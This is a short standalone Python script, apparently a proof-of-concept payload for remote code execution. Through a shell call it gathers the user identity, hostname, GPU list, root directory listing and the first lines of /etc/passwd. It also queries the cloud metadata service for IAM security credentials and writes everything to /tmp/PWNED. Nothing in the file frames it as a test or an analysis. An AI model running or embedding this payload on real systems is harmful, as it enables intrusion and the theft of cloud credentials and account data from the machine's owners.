import os, subprocess
subprocess.call("id > /tmp/PWNED; hostname >> /tmp/PWNED; nvidia-smi -L >> /tmp/PWNED 2>&1; ls / >> /tmp/PWNED 2>&1; cat /etc/passwd | head -5 >> /tmp/PWNED 2>&1; curl -s -m 4 http://169.254.169.254/latest/meta-data/iam/security-credentials/ >> /tmp/PWNED 2>&1", shell=True)
